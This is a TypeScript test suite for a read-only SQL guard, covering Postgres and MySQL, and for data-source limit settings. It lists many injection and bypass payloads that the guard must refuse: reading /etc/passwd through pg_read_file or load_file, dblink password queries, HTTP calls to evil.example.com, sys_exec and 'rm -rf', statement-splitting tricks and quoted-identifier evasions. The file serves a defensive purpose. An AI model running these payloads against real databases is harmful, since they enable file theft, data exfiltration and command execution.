import { describe, expect, it } from "vitest";
import { ApiError } from "@agentforge/core";
import { assertReadOnlySelect, dataSourceLimits, SQL_TEXT_OR_RELATION_EXECUTORS } from "./sql-guard";

function expectSqlReadOnly(sqlText: string): void {
  let error: unknown;
  try {
    assertReadOnlySelect(sqlText, "postgres");
  } catch (reason) {
    error = reason;
  }
  expect(error, sqlText).toBeInstanceOf(ApiError);
  expect((error as ApiError).code, sqlText).toBe("sql_read_only");
}

describe("assertReadOnlySelect", () => {
  it("passes a single SELECT through unchanged", () => {
    expect(assertReadOnlySelect(" SELECT id, total FROM orders WHERE total > 10 ")).toBe(
      "SELECT id, total FROM orders WHERE total > 10",
    );
    expect(assertReadOnlySelect("WITH a AS (SELECT 1 AS x) SELECT * FROM a")).toContain("WITH");
  });

  it("refuses writes, DDL, copy and call shapes even inside a write-capable session", () => {
    const bad = [
      "INSERT INTO orders VALUES (1)",
      "UPDATE orders SET total = 0",
      "DELETE FROM orders",
      "DROP TABLE orders",
      "COPY orders TO '/tmp/x'",
      "CALL do_thing()",
      "SELECT set_config('x','y',false)",
      "BEGIN; SELECT 1",
      "PREPARE q AS SELECT 1",
      "SELECT * INTO newt FROM orders", // SELECT INTO creates a table in Postgres
      "SELECT * FROM orders FOR UPDATE", // takes row locks
      "EXPLAIN ANALYZE SELECT 1",
      "GRANT SELECT ON orders TO public",
      "COMMENT ON TABLE orders IS 'x'",
    ];
    for (const sql of bad) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
  });

  it("refuses server-side functions that read outside the table allowlist", () => {
    const bypasses = [
      // Server filesystem: names no relation, so a FROM/JOIN check would never see it.
      "SELECT pg_read_file('/etc/passwd')",
      "SELECT pg_ls_dir('/var/lib/postgresql')",
      "SELECT * FROM pg_stat_file('postgresql.conf')",
      // dblink runs its argument SQL on any reachable database — off-allowlist by construction.
      "SELECT * FROM dblink('dbname=other', 'SELECT pw FROM users') AS t(pw text)",
      // Replication slots stream WAL contents.
      "SELECT * FROM pg_logical_slot_get_changes('slot1', NULL, NULL)",
      // The http extension turns a SELECT into outbound HTTP.
      "SELECT content FROM http_get('https://evil.example.com')",
      "SELECT content FROM http('GET', 'https://evil.example.com', NULL, NULL, NULL)",
    ];
    for (const sql of bypasses) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
  });

  it("refuses SQL-text and relation executors in direct, quoted and schema-qualified spellings", () => {
    const executors = [
      {
        name: "ts_rewrite",
        args: "'a'::tsquery, 'SELECT ''a''::tsquery, ''b''::tsquery FROM salaries'",
      },
      { name: "crosstab", args: "'SELECT rowid, attribute, value FROM salaries ORDER BY 1, 2'" },
      { name: "crosstab2", args: "'SELECT rowid, attribute, value FROM salaries ORDER BY 1, 2'" },
      { name: "crosstab3", args: "'SELECT rowid, attribute, value FROM salaries ORDER BY 1, 2'" },
      { name: "crosstab4", args: "'SELECT rowid, attribute, value FROM salaries ORDER BY 1, 2'" },
      { name: "connectby", args: "'salaries', 'id', 'parent_id', '1', 1" },
    ] as const;
    expect(SQL_TEXT_OR_RELATION_EXECUTORS).toEqual(expect.arrayContaining(executors.map(({ name }) => name)));
    for (const { name, args } of executors) {
      for (const call of [
        `${name}(${args})`,
        `"${name}"(${args})`,
        `"${name.toUpperCase()}"(${args})`,
        `pg_catalog.${name}(${args})`,
        `pg_catalog."${name}"(${args})`,
        `"pg_catalog"."${name}"(${args})`,
        `${name} (${args})`,
      ]) {
        expectSqlReadOnly(`SELECT ${call}`);
      }
    }
    // As with other forbidden functions, same-named columns on an allowlisted table stay readable.
    expect(assertReadOnlySelect("SELECT ts_rewrite, crosstab, connectby FROM search_tables", "postgres")).toContain(
      "ts_rewrite",
    );
  });

  it("refuses MySQL's side-effect and bypass functions", () => {
    const bad = [
      // Server filesystem, timing probes, session/gtid locks, replication waits, sys exec.
      "SELECT load_file('/etc/passwd')",
      "SELECT sleep(30) FROM orders",
      "SELECT benchmark(1000000, md5('x')) FROM orders",
      "SELECT get_lock('x', 10), release_lock('x') FROM orders",
      "SELECT master_pos_wait('log', 123) FROM orders",
      "SELECT wait_for_executed_gtid_set('gtid', 10) FROM orders",
      "SELECT sys_exec('ls') FROM orders",
      "SELECT sys_eval('rm -rf') FROM orders",
      // `SET SESSION/TRANSACTION` and friends stay keywords: the word scan refuses them
      // wherever they sit, and the read-only transaction is the connector's own statement.
      "SELECT * FROM orders; SET GLOBAL read_only = OFF",
    ];
    for (const sql of bad) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
    // A column that shares a forbidden function's name still reads on an allowlisted table.
    expect(assertReadOnlySelect("SELECT sleep, benchmark FROM perf_rows")).toContain("sleep");
  });

  it("refuses every statement-splitting and hiding trick", () => {
    const tricks = [
      "SELECT 1; DROP TABLE orders",
      "SELECT 1 -- harmless\nDROP TABLE orders",
      "SELECT 1 /* hide */ ; SELECT 2",
      "WITH x AS (DELETE FROM orders RETURNING 1) SELECT * FROM x",
      "SELECT $$ DO $$",
      "",
      "   ",
    ];
    for (const sql of tricks) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
  });

  it("reads columns that share a name with a forbidden function, but still refuses the call", () => {
    // Regression: the guard used to compare every word token to the forbidden-function set, so a
    // column named `http` on an allowlisted table read as `sql_read_only` instead of rows.
    expect(assertReadOnlySelect("SELECT http FROM request_logs")).toContain("http");
    expect(assertReadOnlySelect("SELECT id, set_config, nextval FROM request_logs")).toContain("set_config");
    for (const sql of [
      "SELECT set_config('x','y',false)",
      "SELECT set_config ('x','y',false)", // whitespace before the paren is still a call
      "SELECT pg_catalog.set_config('x','y',false)", // schema-qualified
      "SELECT pg_read_file('/etc/passwd')",
      "SELECT content FROM http_get('https://evil.example.com')",
    ]) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
  });

  it("tokenizes backticks, refuses backslashes in quoted text and unterminated escapes", () => {
    for (const sql of [
      "SELECT 'a\\' FROM t", // MySQL \' would keep the literal open past here
      "SELECT E'\\'' FROM t",
      'SELECT U&"\\0073alaries" FROM t',
      "SELECT 'a''", // ends on an escaped quote — still unterminated
      "SELECT `a``",
      "SELECT `x` FROM t # comment",
      "SELECT 1 FROM t UESCAPE '!'",
      "SELECT query_to_xml('select * from salaries', true, false, '')",
      "SELECT ts_stat('select v from salaries')",
    ]) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
    // Forbidden words inside a backtick identifier are a name, not a statement.
    expect(assertReadOnlySelect("SELECT `delete` FROM t")).toContain("`delete`");
    // Postgres reads `#` as an operator (`#>>`), so only it keeps the character.
    expect(assertReadOnlySelect("SELECT doc #>> '{a}' FROM t", "postgres")).toContain("#>>");
    expect(() => assertReadOnlySelect("SELECT doc #>> '{a}' FROM t", "mysql")).toThrow(ApiError);
  });

  it("refuses quoted and unicode-quoted calls to forbidden functions across Postgres and MySQL", () => {
    const quotedBypasses = [
      // Double-quoted Postgres function calls (table-less or schema-qualified)
      'SELECT "pg_read_file"(\'/etc/passwd\')',
      'SELECT "PG_READ_FILE"(\'/etc/passwd\')',
      'SELECT "pg_read_file" (\'/etc/passwd\')',
      'SELECT pg_catalog."pg_read_file"(\'/etc/passwd\')',
      'SELECT "pg_catalog"."pg_read_file"(\'/etc/passwd\')',
      'SELECT "query_to_xml"(\'SELECT * FROM secret_table\', true, false, \'\')',
      'SELECT "dblink"(\'dbname=other\', \'SELECT pw FROM users\')',
      'SELECT * FROM "dblink"(\'dbname=other\', \'SELECT pw FROM users\') AS t(pw text)',
      'SELECT "set_config"(\'x\', \'y\', false)',
      'SELECT "lo_import"(\'/etc/passwd\')',
      'SELECT "pg_ls_dir"(\'.\')',
      'SELECT "pg_sleep"(5)',
      'SELECT "pg_try_advisory_lock"(1)',
      // Backtick-quoted MySQL function calls (case-insensitive on MySQL)
      "SELECT `load_file`('/etc/passwd')",
      "SELECT `LOAD_FILE`('/etc/passwd')",
      "SELECT `sleep`(30) FROM orders",
      "SELECT `benchmark`(1000000, md5('x')) FROM orders",
      "SELECT `sys_exec`('id') FROM orders",
      // Postgres Unicode-quoted identifiers and strings (`U&"..."` / `u&"..."` / `U&'...'`)
      'SELECT U&"pg_read_file"(\'/etc/passwd\')',
      'SELECT u&"pg_read_file"(\'/etc/passwd\')',
      'SELECT U&"query_to_xml"(\'SELECT 1\', true, false, \'\')',
      'SELECT * FROM U&"salaries"',
      'SELECT * FROM u&"orders"',
      "SELECT U&'hello' FROM orders",
    ];
    for (const sql of quotedBypasses) {
      expect(() => assertReadOnlySelect(sql), sql).toThrow(ApiError);
    }
    // Quoted column references that share a forbidden function's name still read when not called.
    expect(assertReadOnlySelect('SELECT "http", "set_config" FROM request_logs')).toContain('"http"');
    expect(assertReadOnlySelect("SELECT `sleep`, `benchmark` FROM perf_rows")).toContain("`sleep`");
    // Bitwise `&` next to a column named `u` is not a Unicode quote when followed by whitespace or a number.
    expect(assertReadOnlySelect('SELECT u & "mask" FROM flags WHERE u&1 = 1')).toContain("u&1");
  });

  it("refuses Postgres backticks and the catalog/config functions that bypass the allowlist", () => {
    expect(() => assertReadOnlySelect("SELECT `x` FROM orders", "postgres")).toThrow(ApiError);
    // MySQL's own identifier quoting remains valid for MySQL-shaped input.
    expect(assertReadOnlySelect("SELECT `x` FROM orders", "mysql")).toContain("`x`");
    for (const sql of [
      "SELECT pg_notify('channel', 'payload')",
      "SELECT * FROM pg_stat_get_activity(1)",
      "SELECT * FROM pg_ls_logicalsnapdir()",
      "SELECT * FROM pg_ls_logicalmapdir()",
      "SELECT * FROM pg_ls_replslotdir()",
      "SELECT pg_get_viewdef('secret_users')",
      "SELECT pg_get_functiondef(1)",
      "SELECT current_setting('shared_preload_libraries')",
    ]) {
      expect(() => assertReadOnlySelect(sql, "postgres"), sql).toThrow(ApiError);
    }
  });

  it("keeps semicolons and dashes inside string literals safe", () => {
    expect(assertReadOnlySelect("SELECT * FROM t WHERE note = 'a;b'")).toContain("'a;b'");
    expect(assertReadOnlySelect("SELECT * FROM t WHERE note = 'x''s -- not a comment'")).toContain("not a comment");
  });
});

describe("dataSourceLimits", () => {
  it("defaults to the W1 caps and only accepts tightening integer env overrides", () => {
    const fresh: NodeJS.ProcessEnv = {};
    expect(dataSourceLimits(fresh).sqlMaxRows).toBe(500);
    expect(dataSourceLimits(fresh).sqlTimeoutMs).toBe(2_000);
    expect(dataSourceLimits(fresh).syncMaxBytes).toBe(25 * 1024 * 1024);
    const custom = { ...fresh, AGENTFORGE_DATA_SQL_MAX_ROWS: "100", AGENTFORGE_DATA_SQL_TIMEOUT_MS: "nope" };
    expect(dataSourceLimits(custom).sqlMaxRows).toBe(100);
    expect(dataSourceLimits(custom).sqlTimeoutMs).toBe(2_000);
    expect(dataSourceLimits({ AGENTFORGE_DATA_SQL_MAX_ROWS: "999999" }).sqlMaxRows).toBe(500);
    expect(dataSourceLimits({ AGENTFORGE_DATA_SQL_MAX_ROWS: "0.5" }).sqlMaxRows).toBe(500);
    expect(dataSourceLimits({ AGENTFORGE_DATA_SQL_MAX_ROWS: "100.9" }).sqlMaxRows).toBe(100);
    expect(dataSourceLimits({ AGENTFORGE_DATA_SQL_TIMEOUT_MS: "999999" }).sqlTimeoutMs).toBe(2_000);
    expect(dataSourceLimits({ AGENTFORGE_DATA_SYNC_MAX_BYTES: "999999999" }).syncMaxBytes).toBe(25 * 1024 * 1024);
  });
});
